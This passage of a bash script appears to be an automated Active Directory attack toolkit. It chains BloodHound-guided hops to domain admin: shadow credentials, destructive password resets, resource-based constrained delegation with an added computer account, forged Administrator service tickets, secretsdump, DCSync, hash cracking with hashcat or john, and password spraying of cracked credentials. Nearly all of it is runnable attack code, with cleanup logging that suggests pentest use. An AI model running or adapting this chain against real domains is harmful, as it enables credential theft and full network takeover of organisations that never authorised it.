    certipy shadow auto -u "${USER}@${DOMAIN}" ${PASS:+-p "$PASS"} ${HASH:+-hashes "$HASH"} \
      -account "$t" -dc-ip "$DC_IP" > "$LOOT/shadow_$t.txt" 2>&1
    local nt
    nt=$(grep -oiE "(NT hash|Got hash)[^0-9a-f]*[0-9a-f:]*[0-9a-f]{32}" "$LOOT/shadow_$t.txt" | grep -oE '[0-9a-f]{32}' | tail -1)
    if [ -n "$nt" ]; then
      high "shadow-cred recovered '$t' NT hash: $nt; adopting identity $t"
      USER="$t"
      HASH=":$nt"
      PASS=""
      KERB=0
      _build_auth
      echo "KeyCredential added on $t: certipy shadow clear -account $t ..." >> "$LOOT/cleanup.txt"
    else
      note "  shadow via certipy returned no hash (shadow_$t.txt)"
    fi
  elif command -v bloodyAD >/dev/null 2>&1; then
    bAD add shadowCredentials "$t" >/dev/null 2>&1 && note "  shadowCredentials added on $t (bloodyAD)"
  else
    note "  manual: certipy shadow auto -account $t -u $USER@$DOMAIN ..."
  fi
}

_wk_resetpw() {
  local t
  t="$(sam "$1")"
  local np='Pt-Walk1!'
  warn "  [hop] destructive password reset on '$t' -> '$np'"
  if bAD set password "$t" "$np" >/dev/null 2>&1; then
    high "reset '$t' password; adopting identity $t"
    USER="$t"
    PASS="$np"
    HASH=""
    KERB=0
    _build_auth
    echo "PASSWORD RESET on $t (now '$np')" >> "$LOOT/cleanup.txt"
  else
    note "  manual: bloodyAD ... set password '$t' '$np'"
  fi
}

_wk_rbcd() {
  local target="$1" comp="ptbox" cp='Pt-R3lay1!' tcs
  tcs="$(compsam "$target")"
  note "  [hop] RBCD on '$target'"
  if have_imp addcomputer; then
    imp addcomputer "$(dc_target)" "${IMPX[@]}" -computer-name "${comp}\$" -computer-pass "$cp" -dc-ip "$DC_IP" >/dev/null 2>&1 \
      && echo "delete computer ${comp}\$: impacket-addcomputer $(dc_target) -computer-name ${comp}\$ -delete" >> "$LOOT/cleanup.txt"
  fi
  if have_imp rbcd; then
    imp rbcd "$(dc_target)" "${IMPX[@]}" -delegate-from "${comp}\$" -delegate-to "$tcs" -action write -dc-ip "$DC_IP" >/dev/null 2>&1 \
      && echo "clear RBCD on $tcs: impacket-rbcd ... -action remove" >> "$LOOT/cleanup.txt"
  fi
  if have_imp getST; then
    ( cd "$LOOT" && imp getST -spn "cifs/$target" -impersonate Administrator -dc-ip "$DC_IP" "$DOMAIN/${comp}\$:$cp" >/dev/null 2>&1 )
    local tk
    tk=$(ls -t "$LOOT"/Administrator*.ccache 2>/dev/null | head -1)
    if [ -n "$tk" ]; then
      crit "RBCD -> Administrator ticket for $target ($tk)"
      USER="Administrator"
      KERB=1
      PASS=""
      HASH=""
      export KRB5CCNAME="$tk"
      _build_auth
      echo "RBCD Administrator ticket on $target -> $tk" >> "$LOOT/access.txt"
    fi
  fi
}

_wk_constrained() {
  local target="$1"
  note "  [hop] constrained delegation -> getST cifs/$target as Administrator"
  if have_imp getST; then
    ( cd "$LOOT" && imp getST -spn "cifs/$target" -impersonate Administrator -dc-ip "$DC_IP" "$(dc_target)" "${IMPX[@]}" >/dev/null 2>&1 )
    local tk
    tk=$(ls -t "$LOOT"/Administrator*.ccache 2>/dev/null | head -1)
    if [ -n "$tk" ]; then
      crit "constrained-deleg Administrator ticket for $target ($tk)"
      USER="Administrator"
      KERB=1
      export KRB5CCNAME="$tk"
      _build_auth
    fi
  fi
}

_wk_adminon() {
  local target="$1"
  note "  [hop] local admin on '$target' -> secretsdump"
  if have_imp secretsdump; then
    imp secretsdump "${PRINC}@${target}" "${IMPX[@]}" > "$HASHES/dump_$(compsam "$target").txt" 2>/dev/null
    grep -q ':::' "$HASHES/dump_$(compsam "$target").txt" 2>/dev/null && high "dumped local secrets from $target -> hashes/"
  fi
}

_wk_verify() {
  have_nxc || return 0
  "$NXC" smb "$DC_HOST" "${NXCA[@]}" ${KERB:+--use-kcache} -x 'whoami /groups' 2>/dev/null \
    | grep -iE 'pwn3d|domain admins|nt authority' | while read -r l; do
      crit "DOMAIN ADMIN confirmed as $USER: $l"
    done
}

_walk_path() {
  local bhsrc
  bhsrc=$(ls -t "$LOOT"/*bloodhound*.zip "$LOOT"/*.zip 2>/dev/null | head -1)
  [ -n "$bhsrc" ] || bhsrc=$(ls -t "$HOME"/.nxc/data/*.zip 2>/dev/null | head -1)
  [ -n "$bhsrc" ] && [ -f "$TOOLKIT_ROOT/lib/bh_path.py" ] || { note "no BloodHound data to walk"; return; }

  local owned=("${USER}@${DOMAIN^^}")
  while IFS= read -r u; do
    [ -n "$u" ] && owned+=("${u}@${DOMAIN^^}")
  done < <(cat "$HASHES"/*.cracked 2>/dev/null | cut -d: -f1 | sort -u)

  python3 -I "$TOOLKIT_ROOT/lib/bh_path.py" "$bhsrc" --emit "${owned[@]}" > "$OUT/bh_path_edges.txt" 2>/dev/null
  grep -q '^EDGE' "$OUT/bh_path_edges.txt" || { note "no owned->DA path to walk"; return; }

  section "Auto-walking BloodHound path"
  command -v bloodyAD >/dev/null 2>&1 || warn "bloodyAD not installed; group/ACL hops will print manual commands"
  : >> "$LOOT/cleanup.txt"

  while IFS=$'\t' read -r tag ssid sname stype right dsid dname dtype; do
    [ "$tag" = EDGE ] || continue
    case "$right" in
      MemberOf)
        note "  [hop] $sname member of $dname" ;;
      AddMember|AddSelf|GenericAll|WriteDacl|Owns|WriteOwner|GenericWrite)
        if [ "$dtype" = group ]; then _wk_addgroup "$(sam "$dname")"; else _wk_shadow "$dname"; fi ;;
      AddKeyCredentialLink)
        _wk_shadow "$dname" ;;
      ForceChangePassword)
        _wk_resetpw "$dname" ;;
      AllowedToAct)
        _wk_rbcd "$dname" ;;
      AllowedToDelegate)
        _wk_constrained "$dname" ;;
      AdminTo|CanPSRemote|ExecuteDCOM)
        _wk_adminon "$dname" ;;
      GetChangesAll|DCSync|GetChanges)
        phase_dcsync
        _domain_admin_pivot
        ;;
      *)
        note "  [hop] $right on $dname (handle manually)" ;;
    esac
  done < "$OUT/bh_path_edges.txt"

  _wk_verify
  [ -s "$LOOT/cleanup.txt" ] && warn "AD objects modified; review loot/cleanup.txt to revert"
}

phase_walk() {
  creds || { note "walk needs creds"; return; }
  phase_bloodhound
  _walk_path
}

phase_auto() {
  section "AUTO: end-to-end AD chain"
  phase_recon
  phase_passpol
  phase_users
  phase_shares
  creds && phase_ldap
  phase_asrep
  creds && phase_kerberoast
  _adopt_cracked
  creds && phase_bloodhound
  creds && _walk_path
  creds && phase_delegation
  phase_adcs
  creds && phase_gmsa
  creds && phase_laps
  creds && phase_dcsync
  _domain_admin_pivot
  creds && phase_secrets
  creds && phase_shell

  section "AUTO chain complete"
  if [ -s "$LOOT/access.txt" ]; then
    crit "DOMAIN COMPROMISE: access recorded in loot/access.txt; hashes in hashes/"
  else
    note "no automatic DA yet; crack hashes/ONLINE_* and re-run with recovered creds"
  fi
}

_crack() {
  local mode="$1" hf="$2" jfmt="${3:-}"
  [ -s "$hf" ] || return 0
  local base
  base="$(basename "$hf")"

  # Stage hashes for manual lookup on captcha-gated sites before local cracking.
  cp "$hf" "$HASHES/ONLINE_${base}" 2>/dev/null
  note "staged hashes for online lookup: $HASHES/ONLINE_${base}"

  local wl=/usr/share/wordlists/rockyou.txt
  [ -f "$wl" ] || wl=$(ls /usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt 2>/dev/null | head -1)
  if command -v hashcat >/dev/null 2>&1 && [ -n "$wl" ]; then
    note "local crack: hashcat -m $mode $base (10m cap)..."
    timeout 600 hashcat -m "$mode" "$hf" "$wl" --quiet -o "$hf.cracked" >/dev/null 2>&1 || true
    if [ -s "$hf.cracked" ]; then
      crit "CRACKED via hashcat -> $base.cracked"
      awk -F: '{print $NF}' "$hf.cracked" | sort -u >> "$OUT/cracked_pw.txt"
    fi
  elif command -v john >/dev/null 2>&1 && [ -n "$wl" ]; then
    note "local crack: john $base..."
    timeout 600 john ${jfmt:+--format="$jfmt"} --wordlist="$wl" "$hf" >/dev/null 2>&1 || true
    john ${jfmt:+--format="$jfmt"} --show "$hf" 2>/dev/null | grep -E ':' | awk -F: '{print $2}' | grep -v '^$' | sort -u >> "$OUT/cracked_pw.txt"
    [ -s "$OUT/cracked_pw.txt" ] && crit "CRACKED via john"
  else
    note "no local cracker/wordlist; run hashcat -m $mode $base rockyou.txt"
  fi
  [ -s "$OUT/cracked_pw.txt" ] && sort -u "$OUT/cracked_pw.txt" -o "$OUT/cracked_pw.txt"
}

_adopt_cracked() {
  [ -s "$OUT/cracked_pw.txt" ] || return 0
  [ -s "$OUT/users.txt" ] || return 0
  have_nxc || return 0
  section "Adopt cracked credentials"
  local hit
  while IFS= read -r pw; do
    [ -n "$pw" ] || continue
    hit=$("$NXC" smb "$DC_IP" -u "$OUT/users.txt" -p "$pw" --continue-on-success 2>/dev/null | grep -i '\[+\]' | grep -iv 'guest' | head -1)
    if [ -n "$hit" ]; then
      local u
      u=$(printf '%s' "$hit" | grep -oE '\\[A-Za-z0-9._$-]+:' | head -1 | tr -d '\\:')
      [ -n "$u" ] || u=$(printf '%s' "$hit" | awk '{for(i=1;i<=NF;i++) if($i ~ /\\/){split($i,a,"\\");print a[2]}}' | head -1)
      if [ -n "$u" ]; then
        high "adopting cracked domain creds: $u:$pw"
        USER="$u"
        PASS="$pw"
        HASH=""
        KERB=0
        _build_auth
        printf '%s:%s\n' "$u" "$pw" >> "$OUT/cracked_creds.txt"
        printf '%s' "$hit" | grep -qi 'Pwn3d' && crit "adopted account $u is LOCAL ADMIN on $DC_IP"
      fi
    fi
  done < "$OUT/cracked_pw.txt"
}

for ph in $PHASES; do
  case " $LOUD_PHASES " in
    *" $ph "*) [ "$ALL" = 1 ] || has_phase "$ph" || continue ;;
  esac
  if type "phase_$ph" >/dev/null 2>&1; then
    "phase_$ph"
  else
    warn "unknown phase: $ph"
  fi
done

section "done"
sum_finalize
ok "READ THIS FIRST -> $OUT/SUMMARY.md  |  hashes -> $HASHES/  loot -> $LOOT/"
note "next: crack hashes, inspect BloodHound zip, and re-run with higher-priv creds toward DCSync."
